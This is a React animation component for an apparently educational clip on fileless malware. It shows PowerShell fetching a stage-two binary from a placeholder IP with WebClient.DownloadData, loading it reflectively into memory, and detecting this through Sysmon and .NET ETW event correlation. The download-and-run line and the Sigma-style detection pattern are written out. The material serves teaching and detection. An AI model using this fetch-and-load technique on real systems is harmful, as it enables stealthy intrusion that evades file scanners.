'use client';

import { useCallback } from 'react';
import gsap from 'gsap';
import { AnimeClipStage, type ClipTimelineApi } from '../../AnimeClipStage';
import { FilmBackdrop } from '../../FilmBackdrop';
import { clipPace } from '../../clipPace';

const FONT = 'ui-monospace, monospace';

const BEATS = [
  {
    id: 0,
    tag: '01',
    title: 'With AMSI blinded, PowerShell pulls 184 KB over HTTPS straight into RAM without touching NTFS disk',
    story: 'The warehouse receiving door stays padlocked at 0.00 kg while an overhead pneumatic glass air-tube drops glowing parts into mid-air.',
    technical: 'WebClient.DownloadData("https://198.51.100.74/assets/stage2.bin") streams 184 KB (Sysmon EID 3, zero Sysmon EID 11).',
  },
  {
    id: 1,
    tag: '02',
    title: '[System.Reflection.Assembly]::Load($bytes) maps an unbacked MEM_PRIVATE RWX PE at 0x000001E4A2100000',
    story: 'Floating components converge over a violet magnetic levitation ring and snap together into a spinning reconnaissance drone.',
    technical: 'ReflectiveLoader parses MZ/PE headers (4D 5A 90 00), resolves relocations and IAT in RAM, and builds a 96 KB CLR heap.',
  },
  {
    id: 2,
    tag: '03',
    title: 'The payload executes strictly inside powershell.exe (PID 5412) while the digital floor scale reads 0.00 kg',
    story: 'Not a single gram ever crosses the warehouse scale, leaving disk-based file scanners completely silent.',
    technical: 'Zero bytes written to NTFS (0 Sysmon EID 11 FileCreate) and no new child executable appears in the process tree.',
  },
  {
    id: 3,
    tag: '04',
    title: 'Sysmon Event ID 3 paired with .NET Runtime ETW Event ID 152 exposes the empty-path fileless load',
    story: 'An emerald optical beam locks onto the untethered hovering drone and flags that it has zero warehouse receipt on file.',
    technical: 'Correlate Sysmon EID 3 (198.51.100.74:443) + DotNETRuntime ETW EID 152 (FullyQualifiedPath = "") + unbacked RWX RAM.',
  },
];

const CAMERAS = [
  { id: 'WIDE', transform: 'scale(1)' },
  { id: '0.00 KG SCALE', transform: 'scale(1.24) translate(110px, -12px)' },
  { id: 'AIR-TUBE RAM', transform: 'scale(1.25) translate(-4px, -10px)' },
  { id: 'CLR ETW 152', transform: 'scale(1.25) translate(-110px, -12px)' },
];

export function AmsiStep4ReflectiveLoadClip() {
  const build = useCallback(({ root, setBeat }: ClipTimelineApi) => {
    const q = (sel: string) => root.querySelectorAll(sel);
    const tl = gsap.timeline();

    tl.set(q('.amsi4-capsule'), { y: -76, opacity: 0.95 });
    tl.set(q('.amsi4-drone'), { scale: 0.45, opacity: 0, transformOrigin: '0px 0px' });
    tl.set(q('.amsi4-ram-cards'), { opacity: 0.25, y: 10 });
    tl.set(q('.amsi4-beam'), { strokeDasharray: 220, strokeDashoffset: 220, opacity: 0 });
    tl.set(q('.amsi4-etw-card'), { opacity: 0.35, y: 8 });
    tl.set(q('.amsi4-sigma'), { opacity: 0.28, y: 10 });

    // Beat 01: HTTPS capsule drops down pneumatic air-tube
    tl.addLabel('b0').call(() => setBeat(0), [], 'b0');
    tl.to(q('.amsi4-capsule'), { y: 42, opacity: 1, duration: clipPace.travel, ease: 'power2.inOut' }, 'b0');

    // Beat 02: Reflective Assembly::Load maps PE + CLR Heap mid-air
    tl.addLabel('b1', `+=${clipPace.hold}`).call(() => setBeat(1), [], 'b1');
    tl.to(q('.amsi4-capsule'), { opacity: 0, duration: 0.4 }, 'b1');
    tl.to(q('.amsi4-drone'), { scale: 1, opacity: 1, duration: clipPace.travel, ease: 'back.out(1.6)' }, 'b1+=0.15');
    tl.to(q('.amsi4-ram-cards'), { opacity: 1, y: 0, duration: 0.85, ease: 'power2.out' }, 'b1+=0.35');

    // Beat 03: Zero-disk scale confirmation
    tl.addLabel('b2', `+=${clipPace.hold}`).call(() => setBeat(2), [], 'b2');
    tl.to(q('.amsi4-drone'), { y: -6, duration: 0.6, yoyo: true, repeat: 1, ease: 'sine.inOut' }, 'b2');

    // Beat 04: Emerald CLR ETW 152 optical beam catches untethered drone + Sigma hit
    tl.addLabel('b3', `+=${clipPace.hold}`).call(() => setBeat(3), [], 'b3');
    tl.to(q('.amsi4-beam'), { strokeDashoffset: 0, opacity: 1, duration: clipPace.travel, ease: 'power2.out' }, 'b3');
    tl.to(q('.amsi4-etw-card'), { opacity: 1, y: 0, duration: 0.8, ease: 'power2.out' }, 'b3+=0.25');
    tl.to(q('.amsi4-sigma'), { opacity: 1, y: 0, duration: 0.8, ease: 'power2.out' }, 'b3+=0.5');

    tl.to({}, { duration: clipPace.end });
    return tl;
  }, []);

  return (
    <AnimeClipStage
      testId="technical-clip-amsi-step4"
      stageLabel="STEP 04 · ZERO-DISK HTTPS STREAM & REFLECTIVE RAM LOAD"
      mitreId="T1620"
      beats={BEATS}
      cameras={CAMERAS}
      build={build}
    >
      <svg viewBox="0 0 1200 640" className="w-full h-full select-none" aria-label="Step 4 zero-disk HTTPS download, reflective RAM execution, and CLR ETW 152 diagram">
        <defs>
          <linearGradient id="amsi4-brass" x1="0" y1="0" x2="1" y2="1">
            <stop offset="0%" stopColor="#fef08a" />
            <stop offset="55%" stopColor="#ca8a04" />
            <stop offset="100%" stopColor="#854d0e" />
          </linearGradient>
        </defs>

        <FilmBackdrop prefix="amsi4" />

        {/* TOP TELEMETRY BANNER */}
        <g transform="translate(28, 20)">
          <rect width="1144" height="44" rx="8" fill="#130f26" stroke="#7e22ce" strokeWidth="1.5" />
          <rect x="0" y="0" width="8" height="44" rx="4" fill="#a855f7" />
          <text x="22" y="27" fill="#f8fafc" fontFamily={FONT} fontSize="13.5" fontWeight="700">
            WebClient.DownloadData(&quot;https://198.51.100.74/assets/stage2.bin&quot;)  -&gt;  [Assembly]::Load($bytes)
          </text>
          <text x="1124" y="27" textAnchor="end" fill="#d8b4fe" fontFamily={FONT} fontSize="12.5" fontWeight="700">
            MITRE T1620 · ZERO-DISK REFLECTIVE LOAD
          </text>
        </g>

        {/* LEFT BAY: PADLOCKED NTFS WAREHOUSE DOOR & 0.00 KG FLOOR SCALE */}
        <g transform="translate(28, 82)">
          <rect width="314" height="432" rx="10" fill="#0d1729" stroke="#10b981" strokeWidth="1.6" />
          <rect width="314" height="32" rx="10" fill="#0a2820" />
          <text x="14" y="21" fill="#34d399" fontFamily={FONT} fontSize="12" fontWeight="700">
            1 · SEALED NTFS DOOR · 0.00 KG SCALE
          </text>

          {/* Steel Receiving Door + Brass Padlock */}
          <g transform="translate(47, 50)">
            <rect width="220" height="190" rx="6" fill="#1e293b" stroke="#64748b" strokeWidth="2" />
            <line x1="110" y1="0" x2="110" y2="190" stroke="#0f172a" strokeWidth="4" />
            <rect x="64" y="88" width="92" height="12" rx="4" fill="#94a3b8" />
            {/* Padlock */}
            <path d="M98 86 A12 12 0 0 1 122 86" fill="none" stroke="#cbd5e1" strokeWidth="5" />
            <rect x="92" y="86" width="36" height="34" rx="5" fill="url(#amsi4-brass)" stroke="#fef08a" strokeWidth="1.4" />
            <circle cx="110" cy="103" r="4" fill="#0f172a" />
            <text x="110" y="162" textAnchor="middle" fill="#cbd5e1" fontFamily={FONT} fontSize="11" fontWeight="700">
              NTFS DISK LOCKED
            </text>
          </g>

          {/* Digital 0.00 KG Floor Scale */}
          <g transform="translate(20, 258)">
            <rect width="274" height="92" rx="8" fill="#062119" stroke="#10b981" strokeWidth="1.8" />
            <text x="137" y="22" textAnchor="middle" fill="#6ee7b7" fontFamily={FONT} fontSize="10.5" fontWeight="700">
              DIGITAL WAREHOUSE FLOOR SCALE
            </text>
            <text x="137" y="58" textAnchor="middle" fill="#34d399" fontFamily={FONT} fontSize="28" fontWeight="700">
              0.00 KG
            </text>
            <text x="137" y="80" textAnchor="middle" fill="#a7f3d0" fontFamily={FONT} fontSize="10.5">
              0 BYTES WRITTEN · 0 SYSMON EID 11
            </text>
          </g>

          {/* Disk Scanner Verdict */}
          <g transform="translate(20, 364)">
            <rect width="274" height="52" rx="6" fill="#091220" stroke="#334155" strokeWidth="1.2" />
            <text x="14" y="21" fill="#94a3b8" fontFamily={FONT} fontSize="10.5" fontWeight="700">
              FILE-BASED AV / DISK SCANNERS:
            </text>
            <text x="14" y="40" fill="#e2e8f0" fontFamily={FONT} fontSize="11">
              Silent — payload never hits NTFS
            </text>
          </g>
        </g>

        {/* CENTER BAY: PNEUMATIC AIR-TUBE + MID-AIR LEVITATION + VOLATILE RAM CARDS */}
        <g transform="translate(360, 82)">
          <rect width="452" height="432" rx="10" fill="#101226" stroke="#a855f7" strokeWidth="1.6" />
          <rect width="452" height="32" rx="10" fill="#271440" />
          <text x="14" y="21" fill="#e9d5ff" fontFamily={FONT} fontSize="12" fontWeight="700">
            2 · TLS 1.3 AIR-TUBE -&gt; REFLECTIVE RAM LEVITATION
          </text>

          {/* Pneumatic Air-Tube */}
          <g transform="translate(174, 40)">
            <rect x="0" y="0" width="104" height="92" rx="4" fill="#38bdf8" fillOpacity="0.14" stroke="#7dd3fc" strokeWidth="1.8" />
            <rect x="-6" y="0" width="116" height="10" rx="3" fill="#475569" />
            <rect x="-6" y="82" width="116" height="10" rx="3" fill="#a855f7" />

            {/* Descending 4D 5A Capsule */}
            <g transform="translate(52, 46)">
              <g className="amsi4-capsule">
                <rect x="-24" y="-14" width="48" height="28" rx="12" fill="#9333ea" stroke="#fef08a" strokeWidth="2" />
                <text x="0" y="4" textAnchor="middle" fill="#ffffff" fontFamily={FONT} fontSize="11" fontWeight="700">
                  4D 5A
                </text>
              </g>
            </g>
          </g>

          {/* Air-tube Metadata Tag */}
          <text x="20" y="64" fill="#d8b4fe" fontFamily={FONT} fontSize="10.5" fontWeight="700">
            SYSMON EID 3
          </text>
          <text x="20" y="80" fill="#cbd5e1" fontFamily={FONT} fontSize="10.5">
            198.51.100.74:443
          </text>
          <text x="20" y="96" fill="#fde047" fontFamily={FONT} fontSize="10.5" fontWeight="700">
            TLS 1.3 · 184 KB
          </text>

          {/* Hovering Drone + Magnetic Levitation Ring */}
          <g transform="translate(226, 200)">
            <ellipse cx="0" cy="48" rx="110" ry="18" fill="none" stroke="#a855f7" strokeWidth="3.5" />
            <ellipse cx="0" cy="48" rx="76" ry="11" fill="none" stroke="#38bdf8" strokeWidth="1.8" strokeDasharray="6 4" />
            <text x="0" y="76" textAnchor="middle" fill="#c084fc" fontFamily={FONT} fontSize="10.5" fontWeight="700">
              ZERO FLOOR CONTACT · PID 5412 RAM ONLY
            </text>

            {/* Assembled Hover Drone */}
            <g transform="translate(0, 2)">
              <g className="amsi4-drone">
                <line x1="-64" y1="-16" x2="64" y2="16" stroke="#94a3b8" strokeWidth="5" />
                <line x1="-64" y1="16" x2="64" y2="-16" stroke="#94a3b8" strokeWidth="5" />
                <circle cx="-64" cy="-16" r="14" fill="#1e1b4b" stroke="#a855f7" strokeWidth="3" />
                <circle cx="64" cy="-16" r="14" fill="#1e1b4b" stroke="#a855f7" strokeWidth="3" />
                <circle cx="-64" cy="16" r="14" fill="#1e1b4b" stroke="#a855f7" strokeWidth="3" />
                <circle cx="64" cy="16" r="14" fill="#1e1b4b" stroke="#a855f7" strokeWidth="3" />
                <circle cx="0" cy="0" r="30" fill="#1e293b" stroke="url(#amsi4-brass)" strokeWidth="4" />
                <circle cx="0" cy="0" r="12" fill="#e11d48" />
                <circle cx="0" cy="0" r="5" fill="#fecdd3" />
              </g>
            </g>
          </g>

          {/* Exact Volatile RAM Allocation Cards */}
          <g transform="translate(18, 294)">
            <g className="amsi4-ram-cards">
              <rect width="416" height="58" rx="7" fill="#290f1d" stroke="#e11d48" strokeWidth="1.5" />
              <text x="12" y="20" fill="#fda4af" fontFamily={FONT} fontSize="11" fontWeight="700">
                UNBACKED PE :: 0x000001E4A2100000  (MEM_PRIVATE RWX · 184 KB)
              </text>
              <text x="12" y="42" fill="#fef08a" fontFamily={FONT} fontSize="10.5">
                4D 5A 90 00 03 00 00 00 ...  |  FileObject = NULL
              </text>

              <rect y="66" width="416" height="54" rx="7" fill="#1a122e" stroke="#a855f7" strokeWidth="1.4" />
              <text x="12" y="86" fill="#e9d5ff" fontFamily={FONT} fontSize="11" fontWeight="700">
                CLR HEAP :: 0x000001E4A2150000  (RW- · 96 KB)
              </text>
              <text x="12" y="106" fill="#d8b4fe" fontFamily={FONT} fontSize="10.5">
                AssemblyName: Stage2Recon, Version=1.0.0.0
              </text>
            </g>
          </g>
        </g>

        {/* EMERALD OPTICAL CATCH BEAM FROM RIGHT PYLON TO HOVERING DRONE */}
        <path
          className="amsi4-beam"
          d="M846 284 L668 284"
          stroke="#10b981"
          strokeWidth="5"
          strokeLinecap="round"
          strokeDasharray="10 6"
          fill="none"
        />

        {/* RIGHT BAY: .NET RUNTIME ETW EID 152 SENSOR PYLON & TELEMETRY */}
        <g transform="translate(830, 82)">
          <rect width="342" height="432" rx="10" fill="#0d1729" stroke="#10b981" strokeWidth="1.6" />
          <rect width="342" height="32" rx="10" fill="#0a2820" />
          <text x="14" y="21" fill="#34d399" fontFamily={FONT} fontSize="12" fontWeight="700">
            3 · CLR ETW EID 152 OPTICAL CATCH
          </text>

          {/* Optical Sensor Lens Graphic */}
          <g transform="translate(18, 48)">
            <rect width="306" height="92" rx="8" fill="#081e1a" stroke="#10b981" strokeWidth="1.4" />
            <circle cx="44" cy="46" r="24" fill="#064e3b" stroke="#34d399" strokeWidth="3" />
            <circle cx="44" cy="46" r="10" fill="#10b981" />
            <text x="82" y="34" fill="#6ee7b7" fontFamily={FONT} fontSize="12" fontWeight="700">
              .NET RUNTIME ETW SENSOR
            </text>
            <text x="82" y="54" fill="#e2e8f0" fontFamily={FONT} fontSize="11">
              Microsoft-Windows-DotNETRuntime
            </text>
            <text x="82" y="74" fill="#fde047" fontFamily={FONT} fontSize="11" fontWeight="700">
              EVENT ID 152 · AssemblyLoad
            </text>
          </g>

          {/* Raw ETW 152 Event Fields */}
          <g transform="translate(18, 156)">
            <g className="amsi4-etw-card">
              <rect width="306" height="258" rx="8" fill="#091220" stroke="#34d399" strokeWidth="1.5" />
              <text x="14" y="24" fill="#34d399" fontFamily={FONT} fontSize="11" fontWeight="700">
                CAPTURED RUNTIME TELEMETRY
              </text>
              <line x1="14" y1="34" x2="292" y2="34" stroke="#1e3a32" strokeWidth="1" />

              <text x="14" y="58" fill="#cbd5e1" fontFamily={FONT} fontSize="11">
                ProcessId:      <tspan fill="#fde047" fontWeight="700">5412 (powershell.exe)</tspan>
              </text>
              <text x="14" y="82" fill="#cbd5e1" fontFamily={FONT} fontSize="11">
                ClrInstanceID:  <tspan fill="#7dd3fc" fontWeight="700">12</tspan>
              </text>
              <text x="14" y="106" fill="#cbd5e1" fontFamily={FONT} fontSize="11">
                AssemblyName:
              </text>
              <text x="14" y="126" fill="#e9d5ff" fontFamily={FONT} fontSize="11" fontWeight="700">
                Stage2Recon, Version=1.0.0.0
              </text>

              <rect x="12" y="142" width="282" height="44" rx="6" fill="#450a0a" stroke="#f43f5e" strokeWidth="1.4" />
              <text x="22" y="160" fill="#fda4af" fontFamily={FONT} fontSize="10.5" fontWeight="700">
                SMOKING GUN FIELD:
              </text>
              <text x="22" y="178" fill="#ffffff" fontFamily={FONT} fontSize="11.5" fontWeight="700">
                FullyQualifiedPath = &quot;&quot; (EMPTY!)
              </text>

              <text x="14" y="210" fill="#6ee7b7" fontFamily={FONT} fontSize="10.5" fontWeight="700">
                ALLOCATION VERDICT:
              </text>
              <text x="14" y="230" fill="#cbd5e1" fontFamily={FONT} fontSize="10.5">
                MEM_PRIVATE · PAGE_EXECUTE_READWRITE
              </text>
              <text x="14" y="246" fill="#94a3b8" fontFamily={FONT} fontSize="10">
                Zero warehouse receipt on NTFS disk
              </text>
            </g>
          </g>
        </g>

        {/* BOTTOM SIGMA DETECTION BAR */}
        <g transform="translate(28, 530)">
          <g className="amsi4-sigma">
            <rect width="1144" height="88" rx="10" fill="#0b1726" stroke="#10b981" strokeWidth="1.5" />
            <rect x="0" y="0" width="184" height="88" rx="10" fill="#064e3b" />
            <text x="92" y="38" textAnchor="middle" fill="#6ee7b7" fontFamily={FONT} fontSize="12" fontWeight="700">
              SIGMA CORRELATION
            </text>
            <text x="92" y="58" textAnchor="middle" fill="#ecfdf5" fontFamily={FONT} fontSize="11">
              CLR 152 + SYSMON 3
            </text>

            <text x="204" y="28" fill="#fde047" fontFamily={FONT} fontSize="12" fontWeight="700">
              DotNETRuntime EventID: 152  AND  FullyQualifiedPath: &apos;&apos;  AND  AllocationType: &apos;MEM_PRIVATE&apos;
            </text>
            <text x="204" y="50" fill="#7dd3fc" fontFamily={FONT} fontSize="12" fontWeight="700">
              PageProtection: &apos;PAGE_EXECUTE_READWRITE&apos;  +  Sysmon EID 3 (198.51.100.74:443 · 184 KB)
            </text>
            <text x="204" y="72" fill="#cbd5e1" fontFamily={FONT} fontSize="11.5">
              Proves fileless reflective execution in volatile RAM despite zero NTFS writes and blinded AMSI.
            </text>
          </g>
        </g>
      </svg>
    </AnimeClipStage>
  );
}
